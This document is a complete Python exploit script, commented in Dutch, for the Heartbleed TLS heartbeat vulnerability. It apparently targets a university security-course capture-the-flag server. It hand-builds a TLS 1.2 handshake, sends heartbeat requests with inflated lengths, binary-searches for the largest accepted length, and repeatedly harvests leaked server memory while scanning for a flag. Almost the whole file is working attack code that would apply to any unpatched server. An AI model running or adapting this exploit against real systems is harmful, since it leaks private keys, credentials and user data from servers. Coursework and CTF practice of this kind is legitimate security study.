#!/usr/bin/env python3
"""
Heartbleed exploit met automatische lengte-detectie.

Gebruik:
    python3 heartbleed.py                    # auto-detect + harvest
    python3 heartbleed.py --dlen 84          # forceer specifieke lengte
    python3 heartbleed.py --dlen 84 --runs 500
    python3 heartbleed.py --sni legacy.cns.local
"""

import argparse
import hashlib
import hmac
import os
import re
import socket
import struct
import sys
import time

from cryptography import x509
from cryptography.hazmat.primitives.asymmetric import padding
from cryptography.hazmat.primitives.ciphers.aead import AESGCM

HOST = "cns-test.idlab.uantwerpen.be"
PORT = 50021
FLAG_RE = rb"cns\{[^}\r\n]{1,200}\}"


# ---------- TLS 1.2 PRF + AES-GCM record-laag ----------

def prf_sha384(secret, label, seed, length):
    out = bytearray()
    a = label + seed
    while len(out) < length:
        a = hmac.new(secret, a, hashlib.sha384).digest()
        out.extend(hmac.new(secret, a + label + seed, hashlib.sha384).digest())
    return bytes(out[:length])


def encrypt_gcm_record(ct, pt, wk, iv, seq):
    en = struct.pack(">Q", seq)
    aad = en + bytes([ct, 0x03, 0x03]) + struct.pack(">H", len(pt))
    payload = en + AESGCM(wk).encrypt(iv + en, pt, aad)
    return bytes([ct, 0x03, 0x03]) + struct.pack(">H", len(payload)) + payload


def decrypt_gcm_record(ct, pl, wk, iv, seq):
    en = pl[:8]
    c = pl[8:]
    aad = struct.pack(">Q", seq) + bytes([ct, 0x03, 0x03]) + struct.pack(">H", len(c) - 16)
    return AESGCM(wk).decrypt(iv + en, c, aad)


def extract_rsa_pubkey(cert_data):
    p = 7
    clen = int.from_bytes(cert_data[p:p + 3], "big")
    cert = x509.load_der_x509_certificate(cert_data[p + 3:p + 3 + clen])
    return cert.public_key()


def build_client_hello(hostname, cr):
    suites = b"\x00\x9d"  # TLS_RSA_WITH_AES_256_GCM_SHA384
    cs = struct.pack(">H", len(suites)) + suites
    hb = b"\x00\x0f\x00\x01\x01"
    h = hostname.encode()
    entry = b"\x00" + struct.pack(">H", len(h)) + h
    lst = struct.pack(">H", len(entry)) + entry
    sni = b"\x00\x00" + struct.pack(">H", len(lst)) + lst
    exts = struct.pack(">H", len(hb + sni)) + hb + sni
    body = b"\x03\x03" + cr + b"\x00" + cs + b"\x01\x00" + exts
    hs = b"\x01" + struct.pack(">I", len(body))[1:] + body
    return b"\x16\x03\x03" + struct.pack(">H", len(hs)) + hs


# ---------- Heartbeat-probe ----------

def probe(declared_len, payload=b"", pad_len=0, sni=None):
    """Doet TLS 1.2 handshake + één heartbeat, retourneert (status, plaintext)."""
    sni = sni or HOST
    cr = os.urandom(32)
    tr = bytearray()
    buf = bytearray()
    try:
        with socket.create_connection((HOST, PORT), timeout=5.0) as s:
            ch = build_client_hello(sni, cr)
            tr.extend(ch[5:])
            s.sendall(ch)
            sr = pk = None
            done = False
            while not done:
                c = s.recv(4096)
                if not c:
                    return "EOF_PRE", None
                buf.extend(c)
                while len(buf) >= 5:
                    ct = buf[0]
                    rl = struct.unpack(">H", buf[3:5])[0]
                    if len(buf) < 5 + rl:
                        break
                    d = bytes(buf[5:5 + rl])
                    del buf[:5 + rl]
                    if ct == 0x16:
                        tr.extend(d)
                        p = 0
                        while p + 4 <= len(d):
                            ht = d[p]
                            hl = int.from_bytes(d[p + 1:p + 4], "big")
                            if ht == 0x02:
                                sr = d[p + 4:p + 4 + hl][2:34]
                            elif ht == 0x0B:
                                pk = extract_rsa_pubkey(d[p:p + 4 + hl])
                            elif ht == 0x0E:
                                done = True
                            p += 4 + hl
                    elif ct == 0x15:
                        return f"ALERT_PRE:{d.hex()}", None
            if not sr or not pk:
                return "NO_HELLO", None
            pms = b"\x03\x03" + os.urandom(46)
            enc = pk.encrypt(pms, padding.PKCS1v15())
            cke = b"\x10" + struct.pack(">I", len(enc) + 2)[1:] + struct.pack(">H", len(enc)) + enc
            cke_rec = b"\x16\x03\x03" + struct.pack(">H", len(cke)) + cke
            tr.extend(cke)
            m = prf_sha384(pms, b"master secret", cr + sr, 48)
            kb = prf_sha384(m, b"key expansion", sr + cr, 72)
            cwk, swk = kb[0:32], kb[32:64]
            cwiv, swiv = kb[64:68], kb[68:72]
            txh = hashlib.sha384(bytes(tr)).digest()
            vd = prf_sha384(m, b"client finished", txh, 12)
            fh = b"\x14" + struct.pack(">I", len(vd))[1:] + vd
            ccs = b"\x14\x03\x03\x00\x01\x01"
            seq = 0
            fin = encrypt_gcm_record(0x16, fh, cwk, cwiv, seq)
            seq += 1
            s.sendall(cke_rec + ccs + fin)
            hbp = b"\x01" + struct.pack(">H", declared_len) + payload + b"\x00" * pad_len
            hbr = encrypt_gcm_record(0x18, hbp, cwk, cwiv, seq)
            s.sendall(hbr)
            active = False
            sseq = 0
            s.settimeout(2.0)
            while True:
                try:
                    c = s.recv(4096)
                except socket.timeout:
                    return "TIMEOUT", None
                if not c:
                    return "EOF", None
                buf.extend(c)
                while len(buf) >= 5:
                    ct = buf[0]
                    rl = struct.unpack(">H", buf[3:5])[0]
                    if len(buf) < 5 + rl:
                        break
                    d = bytes(buf[5:5 + rl])
                    del buf[:5 + rl]
                    if ct == 0x14:
                        active = True
                        sseq = 0
                        continue
                    if active:
                        try:
                            pl = decrypt_gcm_record(ct, d, swk, swiv, sseq)
                            sseq += 1
                            if ct == 0x18:
                                return "HB_OK", pl
                            if ct == 0x15:
                                return f"ALERT:{pl.hex()}", None
                        except Exception as e:
                            return f"DECRYPT_ERR:{e}", None
    except OSError as e:
        return f"SOCKET:{e}", None
    return "DONE", None


# ---------- Auto-detectie ----------

def find_max_dlen(pad=0, sni=None, verbose=True):
    """Binaire zoektocht naar de grootste dlen die de server accepteert."""
    if verbose:
        print(f"  [auto-detect] test dlen=1...")
    st, _ = probe(1, pad_len=pad, sni=sni)
    if st != "HB_OK":
        return 0
    if verbose:
        print(f"  [auto-detect] test dlen=16384...")
    st, _ = probe(16384, pad_len=pad, sni=sni)
    if st == "HB_OK":
        return 16384
    lo, hi = 1, 16384
    iters = 0
    while lo < hi:
        mid = (lo + hi + 1) // 2
        st, _ = probe(mid, pad_len=pad, sni=sni)
        iters += 1
        if verbose:
            print(f"  [auto-detect] iter {iters}: dlen={mid} → {st}")
        if st == "HB_OK":
            lo = mid
        else:
            hi = mid - 1
    return lo


# ---------- Harvest ----------

def harvest(dlen, pad=0, runs=50, sni=None, verbose=True):
    """Harvest op vaste dlen, zoekt cns{ in de over-read bytes."""
    found = set()
    for i in range(runs):
        st, pl = probe(dlen, pad_len=pad, sni=sni)
        if st != "HB_OK" or pl is None:
            if verbose and i < 2:
                print(f"    run {i+1}: status={st}")
            continue
        # over-read begint na de pad (want de pad is onze eigen data)
        if len(pl) < 3 + dlen:
            continue
        over_read = pl[3 + pad:3 + dlen]
        m = re.search(FLAG_RE, over_read)
        if m:
            flag = m.group(0).decode()
            if flag not in found:
                found.add(flag)
                print(f"    🚩 FLAG (run {i+1}): {flag}")
                return flag
        if verbose and i < 3:
            runs_ascii = re.findall(rb"[ -~]{6,}", over_read)
            if runs_ascii:
                print(f"    run {i+1}: ascii={[r.decode() for r in runs_ascii[:3]]}")
    return None


# ---------- Main ----------

def main():
    p = argparse.ArgumentParser(description="Heartbleed exploit met auto-detectie")
    p.add_argument("--dlen", type=int, default=None, help="Forceer specifieke dlen")
    p.add_argument("--runs", type=int, default=200, help="Aantal harvest-runs")
    p.add_argument("--sni", default=None, help="Override SNI (bv. legacy.cns.local)")
    p.add_argument("--pad", type=int, default=0, help="Padding-lengte (default 0)")
    p.add_argument("--no-sweep", action="store_true", help="Sla de volledige dlen-sweep over")
    args = p.parse_args()

    sni = args.sni
    if sni:
        print(f"[*] SNI override: {sni}")

    # 1. Forceer specifieke dlen als opgegeven
    if args.dlen:
        print(f"\n=== Geforceerde dlen={args.dlen} ({args.runs} runs) ===")
        flag = harvest(args.dlen, pad=args.pad, runs=args.runs, sni=sni)
        if flag:
            print(f"\n>>> FLAG: {flag}")
            sys.exit(0)
        print("[!] Geen flag bij geforceerde dlen. Ga verder met auto-detectie...")

    # 2. Auto-detectie van max dlen
    print(f"\n=== Auto-detectie max dlen (pad={args.pad}) ===")
    max_dlen = find_max_dlen(pad=args.pad, sni=sni)
    print(f"[*] Max dlen = {max_dlen}")

    if max_dlen == 0:
        print("[!] Server accepteert geen enkele dlen. Gestopt.")
        sys.exit(1)

    # 3. Harvest op max_dlen
    print(f"\n=== Harvest op max dlen={max_dlen} ({args.runs} runs) ===")
    flag = harvest(max_dlen, pad=args.pad, runs=args.runs, sni=sni)
    if flag:
        print(f"\n>>> FLAG: {flag}")
        sys.exit(0)

    # 4. Forceer 84 als die verschilt van max
    if max_dlen != 84:
        print(f"\n=== Harvest op dlen=84 expliciet ({args.runs} runs) ===")
        flag = harvest(84, pad=args.pad, runs=args.runs, sni=sni)
        if flag:
            print(f"\n>>> FLAG: {flag}")
            sys.exit(0)

    # 5. Sweep alle dlen
    if not args.no_sweep:
        print(f"\n=== Sweep dlen 1..{max_dlen} (10 runs per dlen) ===")
        for dlen in range(1, max_dlen + 1):
            flag = harvest(dlen, pad=args.pad, runs=10, sni=sni, verbose=False)
            if flag:
                print(f"\n>>> FLAG bij dlen={dlen}: {flag}")
                sys.exit(0)
            if dlen % 10 == 0:
                print(f"  ... dlen={dlen}/{max_dlen}")

    # 6. Probeer alternatieve SNI (uit het certificaat)
    if not sni:
        alt_sni = "legacy.cns.local"
        print(f"\n=== Extra poging met SNI={alt_sni} ===")
        flag = harvest(max_dlen, pad=args.pad, runs=100, sni=alt_sni)
        if flag:
            print(f"\n>>> FLAG: {flag}")
            sys.exit(0)

    print("\n[!] Geen flag gevonden. Volgende stappen:")
    print("    - Run met --runs 1000 voor meer samples")
    print("    - Run met --sni legacy.cns.local (indien nog niet geprobeerd)")
    print("    - Run met --pad 16 (RFC-minimum padding)")


if __name__ == "__main__":
    main()